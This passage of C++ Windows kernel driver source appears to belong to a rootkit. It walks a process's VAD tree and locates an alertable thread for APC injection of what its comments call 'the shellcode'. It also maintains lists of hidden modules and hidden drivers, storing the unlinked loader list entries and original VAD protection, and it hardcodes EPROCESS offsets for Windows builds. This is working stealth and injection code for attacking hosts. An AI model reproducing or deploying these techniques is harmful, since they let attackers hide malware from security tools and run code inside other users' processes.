		ExReleasePushLockExclusiveEx(pageTableCommitmentLock, 0);
		return result;
	}

	nodeToCheck = reinterpret_cast<PRTL_BALANCED_NODE>(&table->BalancedRoot);

	while (true) {
		if (!nodeToCheck)
			break;

		virtualAddressToCompare = reinterpret_cast<PMMVAD_SHORT>(nodeToCheck);
		startAddress = static_cast<ULONG_PTR>(virtualAddressToCompare->StartingVpn);
		endAddress = static_cast<ULONG_PTR>(virtualAddressToCompare->EndingVpn);

		startAddress |= static_cast<ULONG_PTR>(virtualAddressToCompare->StartingVpnHigh) << VPN_SHIFT;
		endAddress |= static_cast<ULONG_PTR>(virtualAddressToCompare->EndingVpnHigh) << VPN_SHIFT;

		if (targetPageAddress < startAddress) {
			child = nodeToCheck->Left;

			if (child) {
				nodeToCheck = child;
				continue;
			}
			*outNode = nodeToCheck;
			result = TableInsertAsLeft;
			break;
		}
		else if (targetPageAddress <= endAddress) {
			*outNode = nodeToCheck;
			result = TableFoundNode;
			break;
		}
		else {
			child = nodeToCheck->Right;

			if (child) {
				nodeToCheck = child;
				continue;
			}

			*outNode = nodeToCheck;
			result = TableInsertAsRight;
			break;
		}
	}
	ExReleasePushLockExclusiveEx(pageTableCommitmentLock, 0);
	return result;
}

/*
* Description:
* FindAlertableThread is responsible for finding an alertable thread within a process.
*
* Parameters:
* @pid		  [_In_ HANDLE] -- The process id to search on.
*
* Returns:
* @thread	  [PETHREAD]	-- PETHREAD object if found, else exception.
*/
_IRQL_requires_max_(APC_LEVEL)
PETHREAD MemoryHandler::FindAlertableThread(_In_ HANDLE pid) {
	ULONG alertableThread = 0;
	ULONG guiThread = 0;
	PETHREAD targetThread = NULL;
	PSYSTEM_PROCESS_INFO info = NULL;
	ULONG infoSize = 0;
	auto infoAllocator = MemoryAllocator<PSYSTEM_PROCESS_INFO>();

	NTSTATUS status = ZwQuerySystemInformation(SystemProcessInformation, NULL, 0, &infoSize);

	while (status == STATUS_INFO_LENGTH_MISMATCH) {
		if (!infoAllocator.Realloc(infoSize)) {
			status = STATUS_INSUFFICIENT_RESOURCES;
			break;
		}

		status = ZwQuerySystemInformation(SystemProcessInformation, infoAllocator.Get(), infoSize, &infoSize);
	}

	if (!NT_SUCCESS(status) || !infoAllocator.IsValid()) {
		infoAllocator.Free();
		ExRaiseStatus(status);
	}
	info = infoAllocator.Get();
	status = STATUS_NOT_FOUND;

	// Iterating the processes information until our pid is found.
	while (info->NextEntryOffset) {
		if (info->UniqueProcessId == pid) {
			status = STATUS_SUCCESS;
			break;
		}
		info = reinterpret_cast<PSYSTEM_PROCESS_INFO>(reinterpret_cast<PUCHAR>(info) + info->NextEntryOffset);
	}

	if (!NT_SUCCESS(status)) {
		infoAllocator.Free();
		ExRaiseStatus(status);
	}

	// Finding a suitable thread.
	for (ULONG i = 0; i < info->NumberOfThreads; i++) {
		if (info->Threads[i].ClientId.UniqueThread == PsGetCurrentThreadId())
			continue;
		status = PsLookupThreadByThreadId(info->Threads[i].ClientId.UniqueThread, &targetThread);

		if (!NT_SUCCESS(status))
			continue;

		if (PsIsThreadTerminating(targetThread)) {
			ObDereferenceObject(targetThread);
			targetThread = NULL;
			continue;
		}

		guiThread = *reinterpret_cast<PULONG64>(reinterpret_cast<PUCHAR>(targetThread) + GUI_THREAD_FLAG_OFFSET) & 
			GUI_THREAD_FLAG_BIT;
		alertableThread = *reinterpret_cast<PULONG64>(reinterpret_cast<PUCHAR>(targetThread) + ALERTABLE_THREAD_FLAG_OFFSET) & 
			ALERTABLE_THREAD_FLAG_BIT;

		if (guiThread != 0 ||
			alertableThread == 0 ||
			*reinterpret_cast<PULONG64>(reinterpret_cast<PUCHAR>(targetThread) + THREAD_KERNEL_STACK_OFFSET) == 0 ||
			*reinterpret_cast<PULONG64>(reinterpret_cast<PUCHAR>(targetThread) + THREAD_CONTEXT_STACK_POINTER_OFFSET) == 0) {
			ObDereferenceObject(targetThread);
			targetThread = NULL;
			continue;
		}
		break;
	}

	if (!targetThread) {
		infoAllocator.Free();
		ExRaiseStatus(STATUS_NOT_FOUND);
	}
	return targetThread;
}

/*
* Description:
* FindHiddenModule is responsible for finding a hidden module entry by module entry information.
*
* Parameters:
* @info [_In_ IoctlHiddenModuleInfo&] -- Module entry information containing PID and module name to search for.
*
* Returns:
* @item [HiddenModuleEntry*]		  -- Pointer to the hidden module entry if found, else exception is raised.
*/
_IRQL_requires_max_(APC_LEVEL)
HiddenModuleEntry* MemoryHandler::FindHiddenModule(_In_ IoctlHiddenModuleInfo& info) const {
	if (!info.ModuleName || !IsValidPath(info.ModuleName) || info.Pid <= SYSTEM_PROCESS_PID)
		ExRaiseStatus(STATUS_INVALID_PARAMETER);

	auto finder = [](_In_ const HiddenModuleEntry* item, _In_ IoctlHiddenModuleInfo& infoToSearch) {
		if (wcslen(item->ModuleName) != wcslen(infoToSearch.ModuleName) || item->Pid != infoToSearch.Pid)
			return false;
		return _wcsicmp(item->ModuleName, infoToSearch.ModuleName) == 0;
	};
	HiddenModuleEntry* item = FindListEntry<HiddenItemsList, HiddenModuleEntry, IoctlHiddenModuleInfo&>(hiddenModules, info, finder);

	if (!item)
		ExRaiseStatus(STATUS_NOT_FOUND);
	return item;
}

/*
* Description:
* FindHiddenModule is responsible for finding a hidden module entry by module entry information.
*
* Parameters:
* @info [_In_ HiddenModuleEntry&] -- Module entry information containing PID and module name to search for.
*
* Returns:
* @item [HiddenModuleEntry*]      -- Pointer to the hidden module entry if found, else exception is raised.
*/
_IRQL_requires_max_(APC_LEVEL)
HiddenModuleEntry* MemoryHandler::FindHiddenModule(_In_ HiddenModuleEntry& info) const {
	if (!IsValidPath(info.ModuleName) || info.Pid <= SYSTEM_PROCESS_PID)
		ExRaiseStatus(STATUS_INVALID_PARAMETER);

	auto finder = [](_In_ const HiddenModuleEntry* item, _In_ HiddenModuleEntry& infoToSearch) {
		if (wcslen(item->ModuleName) != wcslen(infoToSearch.ModuleName) || item->Pid != infoToSearch.Pid)
			return false;
		return _wcsicmp(item->ModuleName, infoToSearch.ModuleName) == 0;
		};
	HiddenModuleEntry* item = FindListEntry<HiddenItemsList, HiddenModuleEntry, HiddenModuleEntry&>(hiddenModules, info, finder);

	if (!item)
		ExRaiseStatus(STATUS_NOT_FOUND);
	return item;
}

/*
* Description:
* FindHiddenDriver is responsible for searching if an item exists in the list of hidden drivers.
*
* Parameters:
* @item	  [HiddenDriverItem*] -- Driver to search for.
*
* Returns:
* @status [ULONG]			  -- If found the index else ITEM_NOT_FOUND.
*/
_IRQL_requires_max_(DISPATCH_LEVEL)
bool MemoryHandler::FindHiddenDriver(_In_ wchar_t* driverPath, _Out_opt_ HiddenDriverEntry** driverEntry) const {
	if (!driverPath || !IsValidPath(driverPath))
		return false;

	auto finder = [](_In_ const HiddenDriverEntry* item, _In_ wchar_t* driverPath) {
		return _wcsicmp(item->DriverPath, driverPath) == 0;
	};
	HiddenDriverEntry* item = FindListEntry<HiddenItemsList, HiddenDriverEntry, wchar_t*>(hiddenDrivers, driverPath, finder);

	if (!item)
		return false;

	if (driverEntry)
		*driverEntry = item;
	return true;
}

/*
* Description:
* AddHiddenModule is responsible for adding an item to the list of hidden modules.
* 
* Parameters:
* @item	  [_Inout_ HiddenModuleEntry&] -- Module to add.
* 
* Returns:
* @bool								   -- Whether successfully added or not.
*/
_IRQL_requires_max_(APC_LEVEL)
bool MemoryHandler::AddHiddenModule(_Inout_ HiddenModuleEntry& item) {
	HiddenModuleEntry* entry = nullptr;

	if (!IsValidPath(item.ModuleName) || item.Pid <= SYSTEM_PROCESS_PID)
		return false;

	__try {
		entry = FindHiddenModule(item);
	}
	__except (EXCEPTION_EXECUTE_HANDLER) {
		if (GetExceptionCode() != STATUS_NOT_FOUND)
			return false;
	}

	if (entry)
		return false;
	entry = AllocateMemory<HiddenModuleEntry*>(sizeof(HiddenModuleEntry));

	if (!entry)
		return false;
	entry->ModuleName = item.ModuleName;
	entry->VadModuleName = item.VadModuleName;
	entry->Pid = item.Pid;
	entry->OriginalVadProtection = item.OriginalVadProtection;
	entry->PebRestored = item.PebRestored;
	entry->OriginalEntry = item.OriginalEntry;
	entry->VadNode = item.VadNode;
	entry->Links.HashLinks = item.Links.HashLinks;
	entry->Links.InInitializationOrderLinks = item.Links.InInitializationOrderLinks;
	entry->Links.InLoadOrderLinks = item.Links.InLoadOrderLinks;
	entry->Links.InMemoryOrderLinks = item.Links.InMemoryOrderLinks;
	AddEntry(&this->hiddenModules, entry);
	return true;
}

/*
* Description:
* AddHiddenDriver is responsible for adding an item to the list of hidden drivers.
*
* Parameters:
* @item	  [_Inout_ HiddenDriverItem&] -- Driver to add.
*
* Returns:
* @bool								  -- Whether successfully added or not.
*/
_IRQL_requires_max_(APC_LEVEL)
bool MemoryHandler::AddHiddenDriver(_Inout_ HiddenDriverEntry& item) {
	if (!IsValidPath(item.DriverPath))
		return false;

	if (FindHiddenDriver(item.DriverPath, nullptr))
		return false;
	HiddenDriverEntry* driverEntry = AllocateMemory<HiddenDriverEntry*>(sizeof(HiddenDriverEntry));

	if (!driverEntry)
		return false;
	driverEntry->OriginalEntry = item.OriginalEntry;
	errno_t err = wcscpy_s(driverEntry->DriverPath, RTL_NUMBER_OF(driverEntry->DriverPath), item.DriverPath);

	if (err != 0) {
		FreeVirtualMemory(driverEntry);
		return false;
	}
	AddEntry(&this->hiddenDrivers, driverEntry);
	return true;
}

/*
* Description:
* ApcInjectionCallback is responsible for handling the APC cleanup.
*
* Parameters:
* @Apc			   [PKAPC]			   -- The received APC.
* @NormalRoutine   [PKNORMAL_ROUTINE*] -- The executed routine, in our case, the shellcode.
* @NormalContext   [PVOID*]			   -- The first parameter.
* @SystemArgument1 [PVOID*]			   -- The second parameter.
* @SystemArgument2 [PVOID*]			   -- The third parameter.
*
* Returns:
* There is no return value.
*/
VOID ApcInjectionCallback(PKAPC Apc, PKNORMAL_ROUTINE* NormalRoutine, PVOID* NormalContext, PVOID* SystemArgument1, PVOID* SystemArgument2) {
	UNREFERENCED_PARAMETER(SystemArgument1);
	UNREFERENCED_PARAMETER(SystemArgument2);

	if (PsIsThreadTerminating(PsGetCurrentThread()))
		*NormalRoutine = NULL;

	if (PsGetCurrentProcessWow64Process())
		PsWrapApcWow64Thread(NormalContext, (PVOID*)NormalRoutine);
	ExFreePoolWithTag(Apc, DRIVER_TAG);
}

/*
* Description:
* PrepareApcCallback is responsible for force the APC execution.
*
* Parameters:
* @Apc			   [PKAPC]			   -- The received APC.
* @NormalRoutine   [PKNORMAL_ROUTINE*] -- The executed routine, in our case, the shellcode.
* @NormalContext   [PVOID*]			   -- The first parameter.
* @SystemArgument1 [PVOID*]			   -- The second parameter.
* @SystemArgument2 [PVOID*]			   -- The third parameter.
*
* Returns:
* There is no return value.
*/
VOID PrepareApcCallback(PKAPC Apc, PKNORMAL_ROUTINE* NormalRoutine, PVOID* NormalContext, PVOID* SystemArgument1, PVOID* SystemArgument2) {
	UNREFERENCED_PARAMETER(NormalRoutine);
	UNREFERENCED_PARAMETER(NormalContext);
	UNREFERENCED_PARAMETER(SystemArgument1);
	UNREFERENCED_PARAMETER(SystemArgument2);

	KeTestAlertThread(UserMode);
	ExFreePoolWithTag(Apc, DRIVER_TAG);
}

/*
* Description:
* GetVadRootOffset is responsible for getting the VadRoot offset depends on the windows version.
*
* Parameters:
* There are no parameters.
*
* Returns:
* @vadRootOffset [ULONG] -- Offset of VAD root.
*/
_IRQL_requires_max_(APC_LEVEL)
ULONG MemoryHandler::GetVadRootOffset() const {
	ULONG vadRootOffset = 0;

	if (WindowsBuildNumber > LATEST_VERSION)
		return vadRootOffset;

	switch (WindowsBuildNumber) {
	case WIN_1507:
		vadRootOffset = 0x608;
		break;
	case WIN_1511:
		vadRootOffset = 0x610;
		break;
	case WIN_1607:
		vadRootOffset = 0x620;
		break;
	case WIN_1703:
	case WIN_1709:
	case WIN_1803:
	case WIN_1809:
		vadRootOffset = 0x628;
		break;
	case WIN_1903:
	case WIN_1909:
		vadRootOffset = 0x658;
		break;
	case WIN_11_24H2:
	case WIN_11_25H2:
	case WIN_11_26H2:
		vadRootOffset = 0x558;
		break;
	default:
		vadRootOffset = 0x7d8;
		break;
	}

	return vadRootOffset;
}

/*
* Description:
* GetPageCommitmentLockOffset is responsible for getting the PageTableCommitmentLock offset depends on the windows version.
* 
* Parameters:
* There are no parameters.
* 
* Returns:
* @pageCommitmentLockOffset [ULONG] -- Offset of PageTableCommitmentLock.
*/
_IRQL_requires_max_(APC_LEVEL)
ULONG MemoryHandler::GetPageCommitmentLockOffset() const {
	ULONG pageCommitmentLockOffset = 0;

	if (WindowsBuildNumber > LATEST_VERSION)
		return pageCommitmentLockOffset;

	switch (WindowsBuildNumber) {
	case WIN_1507:
	case WIN_1511:
	case WIN_1607:
	case WIN_1703:
	case WIN_1709:
	case WIN_1803:
	case WIN_1809:
		pageCommitmentLockOffset = 0x370;
		break;
	case WIN_1903:
	case WIN_1909:
		pageCommitmentLockOffset = 0x378;
		break;
	case WIN_11_24H2:
	case WIN_11_25H2:
	case WIN_11_26H2:
		pageCommitmentLockOffset = 0x260;
		break;
	default:
		pageCommitmentLockOffset = 0x4d0;
		break;
	}

	return pageCommitmentLockOffset;
}
